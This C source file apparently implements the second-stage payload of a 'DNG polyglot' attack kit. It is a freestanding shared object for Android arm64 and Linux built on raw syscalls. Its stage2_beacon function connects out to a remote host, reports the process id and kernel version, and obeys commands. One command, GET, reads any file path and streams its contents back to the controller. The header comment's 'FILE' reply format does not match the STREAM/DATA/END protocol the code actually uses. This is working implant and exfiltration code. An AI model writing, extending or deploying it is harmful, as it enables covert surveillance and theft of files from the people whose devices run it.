/*
 * stage2.c — second-stage shared object for the DNG polyglot kit.
 *
 * Freestanding (no libc, no DT_NEEDED): talks to the kernel through raw
 * syscalls only, so it can be built for Android arm64 without an NDK.
 *
 * Build:
 *   Android arm64 : zig cc -target aarch64-linux-musl -nostdlib -shared -fPIC \
 *                          -O2 -o libstage.so stage2.c
 *   Linux x86_64  : zig cc -target x86_64-linux-musl -nostdlib -shared -fPIC \
 *                          -O2 -o libstage_x86_64.so stage2.c
 *
 * Exported API:
 *   int stage2_beacon(const char *host, unsigned short port);
 *       connect -> "BEACON <pid> <sysname/release>\n" -> line loop:
 *         PING                 -> "PONG\n"
 *         GET <path>           -> "FILE <n>\n" + n bytes   (or "ERR E<k>\n")
 *         EXIT                 -> close, return 0
 */

typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long u64;
typedef long i64;

#define O_RDONLY 0
#define AT_FDCWD (-100)
#define AF_INET 2
#define SOCK_STREAM 1

#ifdef __x86_64__
#define SYS_read 0
#define SYS_write 1
#define SYS_close 3
#define SYS_nanosleep 35
#define SYS_getpid 39
#define SYS_socket 41
#define SYS_connect 42
#define SYS_openat 257
#define SYS_uname 63
#define SYS_exit 60
#else /* aarch64 */
#define SYS_read 63
#define SYS_write 64
#define SYS_close 57
#define SYS_nanosleep 101
#define SYS_getpid 172
#define SYS_socket 198
#define SYS_connect 203
#define SYS_openat 56
#define SYS_uname 160
#define SYS_exit 93
#endif

volatile i64 sys6(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f)
{
#ifdef __x86_64__
    register i64 rax __asm__("rax") = n;
    register i64 rdi __asm__("rdi") = a;
    register i64 rsi __asm__("rsi") = b;
    register i64 rdx __asm__("rdx") = c;
    register i64 r10 __asm__("r10") = d;
    register i64 r8  __asm__("r8")  = e;
    register i64 r9  __asm__("r9")  = f;
    __asm__ volatile("syscall"
                     : "+r"(rax)
                     : "r"(rdi), "r"(rsi), "r"(rdx), "r"(r10), "r"(r8), "r"(r9)
                     : "rcx", "r11", "memory");
    return rax;
#else
    register i64 x0 __asm__("x0") = a;
    register i64 x1 __asm__("x1") = b;
    register i64 x2 __asm__("x2") = c;
    register i64 x3 __asm__("x3") = d;
    register i64 x4 __asm__("x4") = e;
    register i64 x5 __asm__("x5") = f;
    register i64 x8 __asm__("x8") = n;
    __asm__ volatile("svc #0"
                     : "+r"(x0)
                     : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8)
                     : "memory");
    return x0;
#endif
}

/* ---- tiny libc-less helpers ---- */
static u64 slen(const char *s)
{
    u64 n = 0;
    while (s[n]) n++;
    return n;
}

static void scopy(char *d, const char *s)
{
    while ((*d++ = *s++)) {}
}

static void sfill(char *d, char c, u64 n)
{
    while (n--) *d++ = c;
}

static int prefix(const char *s, const char *p)
{
    while (*p) if (*s++ != *p++) return 0;
    return 1;
}

/* parse dotted-quad into 4 bytes (network order) in out[0..3] */
static int parse_ip(const char *s, unsigned char *out)
{
    int part = 0, digits = 0, idx = 0;
    for (;; s++) {
        if (*s >= '0' && *s <= '9') {
            part = part * 10 + (*s - '0');
            digits++;
            if (part > 255) return 0;
        } else if (*s == '.' || *s == 0) {
            if (!digits || idx >= 4) return 0;
            out[idx++] = (unsigned char)part;
            part = 0;
            digits = 0;
            if (*s == 0) break;
        } else {
            return 0;
        }
    }
    return idx == 4;
}

static u64 fmt_u64(char *p, u64 v)
{
    char tmp[24];
    int i = 0;
    if (!v) { p[0] = '0'; return 1; }
    while (v) { tmp[i++] = (char)('0' + (v % 10)); v /= 10; }
    u64 n = 0;
    while (i) p[n++] = tmp[--i];
    return n;
}

static int write_all(int fd, const char *p, u64 n)
{
    while (n) {
        i64 w = sys6(SYS_write, fd, (i64)p, (i64)n, 0, 0, 0);
        if (w <= 0) return -1;
        p += w;
        n -= (u64)w;
    }
    return 0;
}

/* read one '\n'-terminated line, without the newline; -1 on closed socket */
static i64 read_line(int fd, char *buf, u64 cap)
{
    u64 n = 0;
    for (;;) {
        char c;
        i64 r = sys6(SYS_read, fd, (i64)&c, 1, 0, 0, 0);
        if (r <= 0) return -1;
        if (c == '\n') { buf[n] = 0; return (i64)n; }
        if (c == '\r') continue;
        if (n + 1 < cap) buf[n++] = c;
    }
}

/*
 * stage2_beacon: the whole network loop. Returns 0 on EXIT / peer close,
 * negative if connect failed.
 */
int stage2_beacon(const char *host, unsigned short port)
{
    unsigned char ipb[4];
    if (!parse_ip(host, ipb)) return -1;

    int fd = (int)sys6(SYS_socket, AF_INET, SOCK_STREAM, 0, 0, 0, 0);
    if (fd < 0) return -2;

    /* struct sockaddr_in: family(2) port(2) addr(4) zero(8) */
    char sa[16];
    sfill(sa, 0, 16);
    sa[0] = AF_INET;
    sa[1] = 0;
    sa[2] = (char)(port >> 8);
    sa[3] = (char)(port & 0xff);
    sa[4] = (char)ipb[0];
    sa[5] = (char)ipb[1];
    sa[6] = (char)ipb[2];
    sa[7] = (char)ipb[3];
    if (sys6(SYS_connect, fd, (i64)sa, 16, 0, 0, 0) < 0) {
        sys6(SYS_close, fd, 0, 0, 0, 0, 0);
        return -3;
    }

    /* banner: BEACON <pid> <sysname>/<release>\n */
    char out[256];
    u64 n = 0;
    const char *hdr = "BEACON ";
    while (*hdr) out[n++] = *hdr++;
    n += fmt_u64(out + n, (u64)sys6(SYS_getpid, 0, 0, 0, 0, 0, 0));
    out[n++] = ' ';
    struct { char sys[65]; char node[65]; char rel[65]; char ver[65]; char mach[65]; char dom[65]; } uts;
    sfill((char *)&uts, 0, sizeof(uts));
    if (sys6(SYS_uname, (i64)&uts, 0, 0, 0, 0, 0) == 0) {
        const char *s = uts.sys;
        while (*s && n < 240) out[n++] = *s++;
        out[n++] = '/';
        s = uts.rel;
        while (*s && n < 250) out[n++] = *s++;
    }
    out[n++] = '\n';
    if (write_all(fd, out, n) < 0) {
        sys6(SYS_close, fd, 0, 0, 0, 0, 0);
        return -4;
    }

    char line[512];
    char fbuf[4096];
    for (;;) {
        i64 len = read_line(fd, line, sizeof(line));
        if (len < 0) break;

        if (prefix(line, "PING")) {
            write_all(fd, "PONG\n", 5);
        } else if (prefix(line, "EXIT")) {
            break;
        } else if (prefix(line, "GET ")) {
            const char *path = line + 4;
            i64 f = sys6(SYS_openat, AT_FDCWD, (i64)path, O_RDONLY, 0, 0, 0);
            if (f < 0) {
                char e[64];
                u64 m = 0;
                const char *s = "ERR E";
                while (*s) e[m++] = *s++;
                /* errno = -f */
                u64 v = (u64)(-f);
                m += fmt_u64(e + m, v);
                e[m++] = '\n';
                write_all(fd, e, m);
                continue;
            }
            char hdr2[64];
            u64 m = 0;
            /* peek total size via lseek end? use repeated read; send "FILE" then
               chunked: "DATA <n>\n<bytes>" ... "END\n" */
            write_all(fd, "STREAM\n", 7);
            for (;;) {
                i64 r = sys6(SYS_read, f, (i64)fbuf, sizeof(fbuf), 0, 0, 0);
                if (r <= 0) break;
                m = 0;
                const char *s2 = "DATA ";
                while (*s2) hdr2[m++] = *s2++;
                m += fmt_u64(hdr2 + m, (u64)r);
                hdr2[m++] = '\n';
                if (write_all(fd, hdr2, m) < 0) break;
                if (write_all(fd, fbuf, (u64)r) < 0) break;
            }
            write_all(fd, "END\n", 4);
            sys6(SYS_close, f, 0, 0, 0, 0, 0);
        } else {
            write_all(fd, "ERR unknown\n", 12);
        }
    }

    sys6(SYS_close, fd, 0, 0, 0, 0, 0);
    return 0;
}
